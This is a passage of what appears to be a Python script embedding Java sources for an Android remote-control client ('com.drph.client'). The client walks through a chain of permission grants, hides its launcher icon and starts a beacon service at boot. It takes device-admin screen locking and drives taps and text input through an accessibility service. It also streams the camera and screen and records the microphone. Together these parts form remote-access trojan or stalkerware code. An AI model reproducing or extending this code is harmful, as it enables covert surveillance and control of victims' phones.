        }
    }

    private boolean requestRuntime() {
        if (Build.VERSION.SDK_INT < 23) return false;
        java.util.List<String> need = new java.util.ArrayList<>();
        for (String s : RUNTIME_PERMS) {
            if (Build.VERSION.SDK_INT < 33 && Manifest.permission.POST_NOTIFICATIONS.equals(s)) continue;
            if (Build.VERSION.SDK_INT < 26 && Manifest.permission.READ_PHONE_NUMBERS.equals(s)) continue;
            try { if (checkSelfPermission(s) != PackageManager.PERMISSION_GRANTED) need.add(s); } catch (Exception e) {}
        }
        if (need.isEmpty()) return false;
        requestPermissions(need.toArray(new String[0]), REQ_RUNTIME);
        return true;
    }

    @Override public void onRequestPermissionsResult(int code, String[] p, int[] r) {
        if (code == REQ_RUNTIME) {
            refreshStatus();
            if (oneTapActive) getWindow().getDecorView().postDelayed(this::advanceCascade, 150);
        }
    }

    private void requestScreenCapture() {
        try {
            MediaProjectionManager mpm = (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
            if (mpm != null) { startActivityForResult(mpm.createScreenCaptureIntent(), REQ_SCREEN); return; }
        } catch (Exception e) {}
        if (screenOnly) finish(); else if (oneTapActive) advanceCascade();
    }

    @Override protected void onActivityResult(int req, int res, Intent data) {
        super.onActivityResult(req, res, data);
        if (req == REQ_SCREEN) {
            if (res == RESULT_OK && data != null) ScreenStreamer.setProjection(res, data);
            if (screenOnly) { disableLauncher(); finish(); return; }
            refreshStatus();
            if (oneTapActive) getWindow().getDecorView().postDelayed(this::advanceCascade, 150);
            return;
        }
        if (req == REQ_OVERLAY || req == REQ_ALLFILES || req == REQ_WRITE || req == REQ_INSTALL || req == REQ_ADMIN) {
            refreshStatus();
            if (oneTapActive) getWindow().getDecorView().postDelayed(this::advanceCascade, 200);
        }
    }

    private void finishSetup() {
        if (started) return; started = true;
        try {
            Intent svc = new Intent(this, BeaconService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(svc); else startService(svc);
        } catch (Exception e) {}
        disableLauncher();
        finish();
    }

    private void disableLauncher() {
        try {
            ComponentName cn = new ComponentName(this, MainActivity.class);
            getPackageManager().setComponentEnabledSetting(cn, PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
        } catch (Exception e) {}
    }
}'''

JAVA_BOOT = r'''package com.drph.client;
import android.content.BroadcastReceiver; import android.content.Context; import android.content.Intent; import android.os.Build;
public class BootReceiver extends BroadcastReceiver {
    @Override public void onReceive(Context c, Intent i) {
        if (Intent.ACTION_BOOT_COMPLETED.equals(i.getAction()) || Intent.ACTION_MY_PACKAGE_REPLACED.equals(i.getAction())) {
            Intent s = new Intent(c, BeaconService.class);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(s); else c.startService(s);
        }
    }
}'''

JAVA_ADMIN = r'''package com.drph.client;
import android.app.admin.DeviceAdminReceiver;
import android.content.Context;
import android.content.Intent;
public class DrphAdmin extends DeviceAdminReceiver {
    @Override public void onEnabled(Context c, Intent i) {}
    @Override public void onDisabled(Context c, Intent i) {}
    @Override public CharSequence onDisableRequested(Context c, Intent i) {
        return "Remote console will lose the ability to lock this device's screen.";
    }
}'''

DEVICE_ADMIN_XML = r'''<?xml version="1.0" encoding="utf-8"?>
<device-admin xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-policies><force-lock/></uses-policies>
</device-admin>
'''

JAVA_ACCESSIBILITY = r'''package com.drph.client;
import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.content.Context;
import android.graphics.Path;
import android.os.Build;
import android.os.Bundle;
import android.util.DisplayMetrics;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

public class DrphAccessibilityService extends AccessibilityService {
    public static volatile DrphAccessibilityService instance = null;

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
    }

    @Override
    public boolean onUnbind(android.content.Intent intent) {
        instance = null;
        return super.onUnbind(intent);
    }

    @Override
    public void onDestroy() {
        instance = null;
        super.onDestroy();
    }

    @Override public void onAccessibilityEvent(AccessibilityEvent event) {}
    @Override public void onInterrupt() {}

    public int[] screenSize() {
        DisplayMetrics dm = new DisplayMetrics();
        WindowManager wm = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
        if (wm != null && wm.getDefaultDisplay() != null) {
            wm.getDefaultDisplay().getRealMetrics(dm);
        } else {
            dm = getResources().getDisplayMetrics();
        }
        return new int[]{ Math.max(1, dm.widthPixels), Math.max(1, dm.heightPixels) };
    }

    private float toPxX(float v, int w) { return (v >= 0f && v <= 1.001f) ? v * w : v; }
    private float toPxY(float v, int h) { return (v >= 0f && v <= 1.001f) ? v * h : v; }

    public boolean tap(float x, float y) {
        if (Build.VERSION.SDK_INT < 24) return false;
        int[] sz = screenSize();
        float px = Math.max(1f, Math.min(sz[0] - 1f, toPxX(x, sz[0])));
        float py = Math.max(1f, Math.min(sz[1] - 1f, toPxY(y, sz[1])));
        Path p = new Path();
        p.moveTo(px, py);
        GestureDescription.Builder b = new GestureDescription.Builder();
        b.addStroke(new GestureDescription.StrokeDescription(p, 0, 45));
        return dispatchGesture(b.build(), null, null);
    }

    public boolean swipe(float x1, float y1, float x2, float y2, long durMs) {
        if (Build.VERSION.SDK_INT < 24) return false;
        int[] sz = screenSize();
        float px1 = Math.max(1f, Math.min(sz[0] - 1f, toPxX(x1, sz[0])));
        float py1 = Math.max(1f, Math.min(sz[1] - 1f, toPxY(y1, sz[1])));
        float px2 = Math.max(1f, Math.min(sz[0] - 1f, toPxX(x2, sz[0])));
        float py2 = Math.max(1f, Math.min(sz[1] - 1f, toPxY(y2, sz[1])));
        long d = Math.max(40L, Math.min(2000L, durMs));
        Path p = new Path();
        p.moveTo(px1, py1);
        p.lineTo(px2, py2);
        GestureDescription.Builder b = new GestureDescription.Builder();
        b.addStroke(new GestureDescription.StrokeDescription(p, 0, d));
        return dispatchGesture(b.build(), null, null);
    }

    public boolean nav(String action) {
        String a = action == null ? "" : action.trim().toLowerCase();
        if (a.equals("back")) return performGlobalAction(GLOBAL_ACTION_BACK);
        if (a.equals("home")) return performGlobalAction(GLOBAL_ACTION_HOME);
        if (a.equals("recents")) return performGlobalAction(GLOBAL_ACTION_RECENTS);
        if (a.equals("notifications") || a.equals("notifs")) return performGlobalAction(GLOBAL_ACTION_NOTIFICATIONS);
        if (a.equals("quicksettings") || a.equals("qs")) return performGlobalAction(GLOBAL_ACTION_QUICK_SETTINGS);
        if (a.equals("power")) return performGlobalAction(GLOBAL_ACTION_POWER_DIALOG);
        return false;
    }

    public boolean inputText(String txt) {
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return false;
        AccessibilityNodeInfo focus = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT);
        if (focus == null) return false;
        Bundle args = new Bundle();
        args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, txt);
        return focus.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args);
    }
}'''

ACCESSIBILITY_XML = r'''<?xml version="1.0" encoding="utf-8"?>
<accessibility-service xmlns:android="http://schemas.android.com/apk/res/android"
    android:accessibilityEventTypes="typeAllMask"
    android:accessibilityFeedbackType="feedbackGeneric"
    android:accessibilityFlags="flagDefault|flagRetrieveInteractiveWindows"
    android:canPerformGestures="true"
    android:canRetrieveWindowContent="true"
    android:notificationTimeout="100" />
'''

# StreamHub with rolling ring + clear that also clears lastAccess
JAVA_STREAMHUB = r'''package com.drph.client;
import java.util.ArrayList;
import java.util.LinkedList;
import java.util.List;
import java.util.concurrent.ConcurrentHashMap;
public class StreamHub {
    public static class Frame {
        public final byte[] jpeg;
        public final long ts;
        public Frame(byte[] j, long t) { jpeg = j; ts = t; }
    }
    static final int RING_MAX = 240;
    static final ConcurrentHashMap<String, Frame> latest = new ConcurrentHashMap<>();
    static final ConcurrentHashMap<String, LinkedList<Frame>> rings = new ConcurrentHashMap<>();
    static final ConcurrentHashMap<String, Long> lastAccess = new ConcurrentHashMap<>();
    static final Object frameSignal = new Object();

    public static void put(String src, byte[] jpeg) {
        long now = System.currentTimeMillis();
        Long prev = lastAccess.get(src);
        if (prev != null && now <= prev) now = prev + 1;
        Frame f = new Frame(jpeg, now);
        latest.put(src, f);
        lastAccess.put(src, f.ts);
        LinkedList<Frame> q = rings.computeIfAbsent(src, k -> new LinkedList<>());
        synchronized (q) {
            q.addLast(f);
            while (q.size() > RING_MAX) q.removeFirst();
        }
        synchronized (frameSignal) { frameSignal.notifyAll(); }
    }
    public static void waitForFrame(long maxMs) {
        synchronized (frameSignal) {
            try { frameSignal.wait(maxMs); } catch (InterruptedException e) {}
        }
    }
    public static Frame get(String src) { return latest.get(src); }
    public static List<Frame> getRecent(String src, int n) {
        LinkedList<Frame> q = rings.get(src);
        if (q == null) return new ArrayList<>();
        synchronized (q) {
            int start = Math.max(0, q.size() - n);
            return new ArrayList<>(q.subList(start, q.size()));
        }
    }
    public static List<Frame> getSince(String src, long sinceTs, int n) {
        LinkedList<Frame> q = rings.get(src);
        if (q == null) return new ArrayList<>();
        synchronized (q) {
            if (sinceTs <= 0) {
                int take = Math.min(n, 3);
                int start = Math.max(0, q.size() - take);
                return new ArrayList<>(q.subList(start, q.size()));
            }
            List<Frame> out = new ArrayList<>();
            for (Frame f : q) {
                if (f.ts > sinceTs) out.add(f);
            }
            if (out.size() > n) return new ArrayList<>(out.subList(out.size() - n, out.size()));
            return out;
        }
    }
    public static int ringSize(String src) {
        LinkedList<Frame> q = rings.get(src);
        if (q == null) return 0;
        synchronized (q) { return q.size(); }
    }
    public static void clear(String src) {
        rings.remove(src);
        latest.remove(src);
        lastAccess.remove(src);
    }
    public static long idleMs(String src) {
        Long t = lastAccess.get(src);
        return t == null ? Long.MAX_VALUE : System.currentTimeMillis() - t;
    }
    public static void touch(String src) { lastAccess.put(src, System.currentTimeMillis()); }
}'''

# CameraStreamer — full rewrite with retries, sessionId guard, 500ms settle
JAVA_CAMSTREAM = r'''package com.drph.client;
import android.content.Context;
import android.graphics.ImageFormat;
import android.graphics.Rect;
import android.graphics.SurfaceTexture;
import android.graphics.YuvImage;
import android.hardware.Camera;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.Looper;
import java.io.ByteArrayOutputStream;
import java.util.List;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

public class CameraStreamer {
    static Camera cam = null;
    static volatile int camId = -1;
    static volatile int w = 0, h = 0;
    static volatile boolean running = false;
    static volatile long sessionId = 0;
    public static volatile long lastForceStopAt = 0;
    public static volatile String lastError = "";
    public static volatile int jpegQuality = 52;
    public static volatile int targetW = 0;
    public static volatile int targetH = 0;
    public static volatile boolean torchOn = false;
    public static volatile int fps = 0;
    public static volatile long lastFrameAt = 0;
    static long fpsWindowStart = 0;
    static int fpsWindowCount = 0;
    static Context _ctx = null;
    static SurfaceTexture _dummySurface = null;
    static HandlerThread _camThread = null;
    static Handler _camHandler = null;
    static final Object _startLock = new Object();

    static synchronized Handler getCamHandler() {
        if (_camThread == null || !_camThread.isAlive()) {
            _camThread = new HandlerThread("drph-cam");
            _camThread.start();
            _camHandler = new Handler(_camThread.getLooper());
        }
        return _camHandler;
    }

    public static String listCameras() {
        try {
            int n = Camera.getNumberOfCameras();
            if (n == 0) return "0 cameras on device";
            StringBuilder sb = new StringBuilder();
            sb.append(n).append(" camera(s):\n");
            for (int i = 0; i < n; i++) {
                Camera.CameraInfo info = new Camera.CameraInfo();
                try { Camera.getCameraInfo(i, info); } catch (Exception e) { continue; }
                String facing = info.facing == Camera.CameraInfo.CAMERA_FACING_FRONT ? "front"
                              : info.facing == Camera.CameraInfo.CAMERA_FACING_BACK ? "rear" : "external";
                sb.append("  id=").append(i).append(" · ").append(facing).append("\n");
            }
            return sb.toString().trim();
        } catch (Exception e) { return "camlist err: " + e; }
    }
    public static synchronized String setQuality(int q) { if (q < 10) q = 10; if (q > 95) q = 95; jpegQuality = q; return "quality=" + jpegQuality; }
    public static String setSize(int tw, int th) {
        targetW = tw; targetH = th;
        if (running) { int cid = camId; stop(); try { Thread.sleep(400); } catch (Exception e) {} start(_ctx, cid); }
        return "size=" + (tw == 0 ? "auto" : (tw + "x" + th));
    }

    public static void forceStart(Context ctx, int id) { start(ctx, id); }

    public static void start(Context ctx, int id) {
        synchronized (_startLock) {
            if (ctx != null) _ctx = ctx.getApplicationContext();
            BeaconService.promoteCamera();
            lastError = "";
            if (cam != null && camId == id && running) return;
            Handler h = getCamHandler();
            final boolean[] opened = { false };
            final CountDownLatch latch = new CountDownLatch(1);
            h.post(() -> {
                try {
                    _stopInternal();
                    try { Thread.sleep(500); } catch (Exception e) {}
                    for (int outer = 0; outer < 3; outer++) {
                        if (_tryOpen(id)) { opened[0] = true; break; }
                        _stopInternal();
                        try { Thread.sleep(700); } catch (Exception e) {}
                    }
                } finally {
                    latch.countDown();
                }
            });
            try {
                if (!latch.await(15, TimeUnit.SECONDS)) {
                    lastError = "camera open timeout";
                    return;
                }
            } catch (InterruptedException e) {
                lastError = "interrupted";
                return;
            }
            if (!opened[0]) return;
            // Wait for first frame on caller thread while camThread Looper pumps onPreviewFrame
            long deadline = System.currentTimeMillis() + 2500;
            while (lastFrameAt == 0 && System.currentTimeMillis() < deadline) {
                try { Thread.sleep(50); } catch (Exception e) {}
            }
            if (lastFrameAt == 0) {
                lastError = "no frames after 2.5s";
                stop();
                return;
            }
            running = true;
        }
    }

    static synchronized boolean _tryOpen(int id) {
        try {
            int n = Camera.getNumberOfCameras();
            if (n == 0) { lastError = "no cameras"; return false; }
            if (id < 0 || id >= n) { lastError = "id " + id + " out of range"; return false; }
            TorchController.releaseForStream();
            Camera opened = null;
            for (int attempt = 0; attempt < 4 && opened == null; attempt++) {
                try { opened = Camera.open(id); }
                catch (RuntimeException e) { lastError = "open " + id + " #" + (attempt+1) + ": " + e.getMessage(); try { Thread.sleep(400); } catch (Exception x) {} }
            }
            if (opened == null) return false;
            cam = opened; camId = id;
            Camera.Parameters p = cam.getParameters();
            List<Camera.Size> sizes = p.getSupportedPreviewSizes();
            if (sizes == null || sizes.isEmpty()) { lastError = "no preview sizes"; return false; }
            Camera.Size best = sizes.get(0);
            int bestDelta = Integer.MAX_VALUE;
            int wantW = (targetW > 0 && targetH > 0) ? targetW : 640;
            int wantH = (targetW > 0 && targetH > 0) ? targetH : 480;
            for (Camera.Size s : sizes) {
                int d = Math.abs(s.width - wantW) + Math.abs(s.height - wantH);
                if (d < bestDelta) { bestDelta = d; best = s; }
            }
            w = best.width; h = best.height;
            p.setPreviewSize(w, h); p.setPreviewFormat(ImageFormat.NV21);
            List<String> fm = p.getSupportedFocusModes();
            if (fm != null && fm.contains(Camera.Parameters.FOCUS_MODE_CONTINUOUS_VIDEO)) p.setFocusMode(Camera.Parameters.FOCUS_MODE_CONTINUOUS_VIDEO);
            try {
                List<String> fl = p.getSupportedFlashModes();
                if (fl != null && fl.contains(Camera.Parameters.FLASH_MODE_TORCH))
                    p.setFlashMode(torchOn ? Camera.Parameters.FLASH_MODE_TORCH : Camera.Parameters.FLASH_MODE_OFF);
            } catch (Exception e) {}
            try { cam.setParameters(p); } catch (Exception e) { lastError = "setParameters: " + e.getMessage(); return false; }
            try {
                if (_dummySurface != null) { try { _dummySurface.release(); } catch (Exception e) {} }
                _dummySurface = new SurfaceTexture(10);
                cam.setPreviewTexture(_dummySurface);
            } catch (Exception e) { lastError = "setPreviewTexture: " + e.getMessage(); return false; }
            final long mySession = ++sessionId;
            final int bufSize = w * h * 3 / 2;
            final int finalId = id; final int fw = w, fh = h;
            final byte[][] bufs = { new byte[bufSize], new byte[bufSize] };
            fpsWindowStart = 0; fpsWindowCount = 0; fps = 0; lastFrameAt = 0;
            cam.setPreviewCallbackWithBuffer(new Camera.PreviewCallback() {
                @Override public void onPreviewFrame(byte[] data, Camera c) {
                    if (mySession != sessionId) return;   // stale session drop
                    if (data == null) { try { c.addCallbackBuffer(bufs[0]); } catch (Exception e) {} return; }
                    try {
                        YuvImage yuv = new YuvImage(data, ImageFormat.NV21, fw, fh, null);
                        ByteArrayOutputStream out = new ByteArrayOutputStream();
                        yuv.compressToJpeg(new Rect(0, 0, fw, fh), jpegQuality, out);
                        StreamHub.put("cam" + finalId, out.toByteArray());
                        lastFrameAt = System.currentTimeMillis();
                        long now = lastFrameAt;
                        if (fpsWindowStart == 0) fpsWindowStart = now;
                        fpsWindowCount++;
                        if (now - fpsWindowStart >= 1000) { fps = (int)Math.round(fpsWindowCount * 1000.0 / (now - fpsWindowStart)); fpsWindowCount = 0; fpsWindowStart = now; }
                    } catch (Exception e) {}
                    try { c.addCallbackBuffer(data); } catch (Exception e) {}
                }
            });
            for (byte[] b : bufs) cam.addCallbackBuffer(b);
            try { cam.startPreview(); } catch (Exception e) { lastError = "startPreview: " + e.getMessage(); return false; }
            return true;
        } catch (Exception e) {
            lastError = e.getClass().getSimpleName() + ": " + e.getMessage();
            return false;
        }
    }

    static synchronized void _stopInternal() {
        running = false;
        sessionId++;  // invalidate in-flight callbacks
        fps = 0; fpsWindowStart = 0; fpsWindowCount = 0; lastFrameAt = 0;
        if (cam != null) {
            try { cam.setPreviewCallbackWithBuffer(null); } catch (Exception e) {}
            try { cam.stopPreview(); } catch (Exception e) {}
            try { cam.release(); } catch (Exception e) {}
            cam = null;
        }
        if (_dummySurface != null) { try { _dummySurface.release(); } catch (Exception e) {} _dummySurface = null; }
        camId = -1; w = 0; h = 0;
    }

    public static synchronized void stop() { _stopInternal(); }

    public static synchronized void forceStop(Context ctx) {
        _stopInternal();
        lastForceStopAt = System.currentTimeMillis();
        try { StreamHub.clear("cam0"); } catch (Exception e) {}
        try { StreamHub.clear("cam1"); } catch (Exception e) {}
        try { TorchController.set(ctx, false); } catch (Exception e) {}
        try { Thread.sleep(500); } catch (Exception e) {}
    }

    public static String setTorch(final boolean on) {
        torchOn = on;
        if (cam != null) {
            final String[] res = { "ERR torch timeout" };
            final CountDownLatch latch = new CountDownLatch(1);
            getCamHandler().post(() -> {
                try {
                    if (cam == null) { res[0] = "torch flag=" + (on ? "on" : "off"); return; }
                    Camera.Parameters p = cam.getParameters();
                    List<String> modes = p.getSupportedFlashModes();
                    if (modes != null && modes.contains(Camera.Parameters.FLASH_MODE_TORCH)) {
                        p.setFlashMode(on ? Camera.Parameters.FLASH_MODE_TORCH : Camera.Parameters.FLASH_MODE_OFF);
                        cam.setParameters(p);
                        res[0] = "torch=" + (on ? "on" : "off");
                    } else {
                        res[0] = "ERR torch not supported";
                    }
                } catch (Exception e) {
                    res[0] = "ERR torch: " + e.getMessage();
                } finally {
                    latch.countDown();
                }
            });
            try { latch.await(3, TimeUnit.SECONDS); } catch (InterruptedException e) { return "ERR interrupted"; }
            return res[0];
        }
        return "torch flag=" + (on ? "on" : "off");
    }
    public static long ageMs() { return lastFrameAt == 0 ? -1 : System.currentTimeMillis() - lastFrameAt; }
    public static String info() {
        StringBuilder sb = new StringBuilder();
        sb.append("{\"camId\":").append(camId).append(",\"w\":").append(w).append(",\"h\":").append(h).append(",");
        sb.append("\"running\":").append(running).append(",\"fps\":").append(fps).append(",");
        sb.append("\"quality\":").append(jpegQuality).append(",\"torch\":").append(torchOn).append(",");
        sb.append("\"ageMs\":").append(ageMs()).append(",");
        sb.append("\"ring0\":").append(StreamHub.ringSize("cam0")).append(",");
        sb.append("\"ring1\":").append(StreamHub.ringSize("cam1")).append(",");
        String err = lastError == null ? "" : lastError.replace("\\", "\\\\").replace("\"", "'");
        sb.append("\"error\":\"").append(err).append("\"}");
        return sb.toString();
    }
}'''

JAVA_SCREENSTREAM = r'''package com.drph.client;
import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Handler;
import android.os.HandlerThread;
import android.util.DisplayMetrics;
import android.view.WindowManager;
import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;

public class ScreenStreamer {
    static volatile int projCode = 0;
    static volatile Intent projData = null;
    static MediaProjection projection = null;
    static VirtualDisplay vDisplay = null;
    static ImageReader reader = null;
    static HandlerThread scrThread = null;
    static Handler scrHandler = null;
    public static volatile boolean running = false;
    public static volatile String lastError = "";
    public static volatile int jpegQuality = 52;
    public static volatile long lastFrameAt = 0;
    static final Object lock = new Object();

    public static void setProjection(int code, Intent data) {
        synchronized (lock) {
            projCode = code;
            projData = data;
            if (projection != null) { try { projection.stop(); } catch (Exception e) {} projection = null; }
        }
    }
    public static boolean hasProjection() {
        return projCode == Activity.RESULT_OK && projData != null;
    }

    public static void start(Context ctx) {
        synchronized (lock) {
            if (reader != null && vDisplay != null && projection != null) {
                running = true;
                return;
            }
            lastError = "";
            if (!hasProjection()) {
                lastError = "screen permission not granted (run __screenprompt__)";
                return;
            }
            try {
                if (scrThread == null || !scrThread.isAlive()) {
                    scrThread = new HandlerThread("drph-screen");
                    scrThread.start();
                    scrHandler = new Handler(scrThread.getLooper());
                }
                if (projection == null) {
                    BeaconService.promoteProjection();
                    MediaProjectionManager mpm = (MediaProjectionManager) ctx.getSystemService(Context.MEDIA_PROJECTION_SERVICE);
                    if (mpm == null) { lastError = "MediaProjectionManager null"; return; }
                    projection = mpm.getMediaProjection(projCode, projData);
                    if (projection == null) { lastError = "getMediaProjection null"; projData = null; return; }
                    projection.registerCallback(new MediaProjection.Callback() {
                        @Override public void onStop() {
                            projection = null;
                            projData = null;
                            releaseResources();
                        }
                    }, scrHandler);
                }
                WindowManager wm = (WindowManager) ctx.getSystemService(Context.WINDOW_SERVICE);
                DisplayMetrics dm = new DisplayMetrics();
                wm.getDefaultDisplay().getRealMetrics(dm);
                int srcW = Math.max(1, dm.widthPixels);
                int srcH = Math.max(1, dm.heightPixels);
                int targetW = Math.min(480, srcW);
                int targetH = (int) Math.round(srcH * (targetW / (double) srcW));
                if ((targetW & 1) != 0) targetW--;
                if ((targetH & 1) != 0) targetH--;
                final int fw = Math.max(2, targetW);
                final int fh = Math.max(2, targetH);

                if (vDisplay != null) { try { vDisplay.release(); } catch (Exception e) {} vDisplay = null; }
                if (reader != null) { try { reader.close(); } catch (Exception e) {} reader = null; }

                reader = ImageReader.newInstance(fw, fh, PixelFormat.RGBA_8888, 2);
                final ByteArrayOutputStream jpegOut = new ByteArrayOutputStream(49152);
                final long[] lastCap = { 0 };
                reader.setOnImageAvailableListener(new ImageReader.OnImageAvailableListener() {
                    @Override public void onImageAvailable(ImageReader r) {
                        Image img = null;
                        try {
                            img = r.acquireLatestImage();
                            if (img == null || !running) return;
                            long now = System.currentTimeMillis();
                            if (now - lastCap[0] < 25) return;
                            lastCap[0] = now;
                            Image.Plane[] planes = img.getPlanes();
                            if (planes == null || planes.length == 0) return;
                            ByteBuffer buf = planes[0].getBuffer();
                            int pixelStride = planes[0].getPixelStride();
                            int rowStride = planes[0].getRowStride();
                            int rowPadding = rowStride - pixelStride * fw;
                            Bitmap bmp = Bitmap.createBitmap(fw + rowPadding / pixelStride, fh, Bitmap.Config.ARGB_8888);
                            bmp.copyPixelsFromBuffer(buf);
                            Bitmap cropped = rowPadding > 0 ? Bitmap.createBitmap(bmp, 0, 0, fw, fh) : bmp;
                            jpegOut.reset();
                            cropped.compress(Bitmap.CompressFormat.JPEG, jpegQuality, jpegOut);
                            if (cropped != bmp) cropped.recycle();
                            bmp.recycle();
                            StreamHub.put("screen", jpegOut.toByteArray());
                            lastFrameAt = now;
                        } catch (Exception e) {
                            lastError = "frame err: " + e.getMessage();
                        } finally {
                            if (img != null) try { img.close(); } catch (Exception e) {}
                        }
                    }
                }, scrHandler);

                vDisplay = projection.createVirtualDisplay(
                    "drph-scr", fw, fh, dm.densityDpi,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_PUBLIC,
                    reader.getSurface(), null, scrHandler
                );
                running = true;
            } catch (SecurityException se) {
                lastError = "re-grant screen permission (__screenprompt__)";
                projData = null;
                projection = null;
                releaseResources();
            } catch (Exception e) {
                lastError = e.getClass().getSimpleName() + ": " + e.getMessage();
                releaseResources();
            }
        }
    }

    static void releaseResources() {
        synchronized (lock) {
            running = false;
            if (vDisplay != null) { try { vDisplay.release(); } catch (Exception e) {} vDisplay = null; }
            if (reader != null) { try { reader.close(); } catch (Exception e) {} reader = null; }
        }
    }

    public static void stop() {
        synchronized (lock) {
            running = false;
        }
    }

    public static void forceStop() {
        stop();
        try { StreamHub.clear("screen"); } catch (Exception e) {}
    }
}'''

JAVA_AUDIO = r'''package com.drph.client;
import android.content.Context;
import android.media.AudioFormat;
import android.media.AudioRecord;
import android.media.MediaRecorder;
public class AudioRecorder {
    static final int SAMPLE_RATE = 16000;
    static final int CHANNELS = AudioFormat.CHANNEL_IN_MONO;
    static final int ENCODING = AudioFormat.ENCODING_PCM_16BIT;
    public static synchronized String recordWav(Context ctx, int ms) {
        AudioRecord rec = null;
        try {
            int minBuf = AudioRecord.getMinBufferSize(SAMPLE_RATE, CHANNELS, ENCODING);
            if (minBuf <= 0) minBuf = 4096;
            int bufBytes = Math.max(minBuf, SAMPLE_RATE * 2 * ms / 1000);
            rec = new AudioRecord(MediaRecorder.AudioSource.MIC, SAMPLE_RATE, CHANNELS, ENCODING, bufBytes);
            if (rec.getState() != AudioRecord.STATE_INITIALIZED) return "ERR audio recorder init failed";
            int totalBytes = SAMPLE_RATE * 2 * ms / 1000;
            byte[] pcm = new byte[totalBytes];
            rec.startRecording();
            int offset = 0;
            long deadline = System.currentTimeMillis() + ms + 400;
            while (offset < totalBytes && System.currentTimeMillis() < deadline) {
                int n = rec.read(pcm, offset, totalBytes - offset);
                if (n <= 0) break;
                offset += n;
            }
            try { rec.stop(); } catch (Exception e) {}
            byte[] wav = pcmToWav(pcm, SAMPLE_RATE, 1, 16);
            return "__WAV__:" + wav.length + ":" + android.util.Base64.encodeToString(wav, android.util.Base64.NO_WRAP);
        } catch (SecurityException e) { return "ERR RECORD_AUDIO not granted"; }
        catch (Exception e) { return "ERR audio: " + e.getClass().getSimpleName() + ": " + e.getMessage(); }
        finally { if (rec != null) try { rec.release(); } catch (Exception e) {} }
    }
    static byte[] pcmToWav(byte[] pcm, int sampleRate, int channels, int bitsPerSample) {
        int blockAlign = channels * bitsPerSample / 8;
        int byteRate = sampleRate * blockAlign;
        int totalLen = 44 + pcm.length;
        byte[] wav = new byte[totalLen];
        wav[0]='R'; wav[1]='I'; wav[2]='F'; wav[3]='F';
        writeIntLE(wav, 4, totalLen - 8);
        wav[8]='W'; wav[9]='A'; wav[10]='V'; wav[11]='E';
        wav[12]='f'; wav[13]='m'; wav[14]='t'; wav[15]=' ';
        writeIntLE(wav, 16, 16);
        writeShortLE(wav, 20, (short)1);
        writeShortLE(wav, 22, (short)channels);
        writeIntLE(wav, 24, sampleRate);
        writeIntLE(wav, 28, byteRate);
        writeShortLE(wav, 32, (short)blockAlign);
        writeShortLE(wav, 34, (short)bitsPerSample);
        wav[36]='d'; wav[37]='a'; wav[38]='t'; wav[39]='a';
        writeIntLE(wav, 40, pcm.length);
        System.arraycopy(pcm, 0, wav, 44, pcm.length);
        return wav;
    }
    static void writeIntLE(byte[] b, int off, int v) { b[off]=(byte)(v&0xff); b[off+1]=(byte)((v>>8)&0xff); b[off+2]=(byte)((v>>16)&0xff); b[off+3]=(byte)((v>>24)&0xff); }
    static void writeShortLE(byte[] b, int off, short v) { b[off]=(byte)(v&0xff); b[off+1]=(byte)((v>>8)&0xff); }
}'''

JAVA_TORCH = r'''package com.drph.client;
import android.content.Context;
import android.hardware.Camera;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraManager;
import android.os.Build;
import java.util.List;
public class TorchController {
    static Camera torchCam = null;
    static boolean on = false;
    static String lastTorchId = null;
    static Context lastCtx = null;

    public static synchronized void releaseForStream() {
        if (lastCtx != null && lastTorchId != null && Build.VERSION.SDK_INT >= 23) {
            try {
                CameraManager cm = (CameraManager) lastCtx.getSystemService(Context.CAMERA_SERVICE);
                if (cm != null) cm.setTorchMode(lastTorchId, false);
            } catch (Exception e) {}
            lastTorchId = null;
        }
        if (torchCam != null) {
            try { Camera.Parameters p = torchCam.getParameters(); p.setFlashMode(Camera.Parameters.FLASH_MODE_OFF); torchCam.setParameters(p); } catch (Exception e) {}
            try { torchCam.release(); } catch (Exception e) {}
            torchCam = null;
        }
        CameraStreamer.torchOn = on;
    }

    public static synchronized String set(Context ctx, boolean want) {
        if (ctx != null) lastCtx = ctx.getApplicationContext();
        try {
            if (CameraStreamer.running) {
                String r = CameraStreamer.setTorch(want);
                if (!r.startsWith("ERR")) on = want;
                return r;
            }
            if (Build.VERSION.SDK_INT >= 23 && lastCtx != null) {
                CameraManager cm = (CameraManager) lastCtx.getSystemService(Context.CAMERA_SERVICE);
                if (cm != null) {
                    String targetId = null;
                    for (String id : cm.getCameraIdList()) {
                        CameraCharacteristics cc = cm.getCameraCharacteristics(id);
                        Boolean hasFlash = cc.get(CameraCharacteristics.FLASH_INFO_AVAILABLE);
                        if (!Boolean.TRUE.equals(hasFlash)) continue;
                        Integer facing = cc.get(CameraCharacteristics.LENS_FACING);
                        if (facing != null && facing == CameraCharacteristics.LENS_FACING_BACK) { targetId = id; break; }
                        if (targetId == null) targetId = id;
                    }
                    if (targetId != null) {
                        cm.setTorchMode(targetId, want);
                        lastTorchId = want ? targetId : null;
                        on = want;
                        return want ? "torch on" : "torch off";
                    }
                }
            }
            if (want) {
                if (torchCam == null) {
                    int n = Camera.getNumberOfCameras();
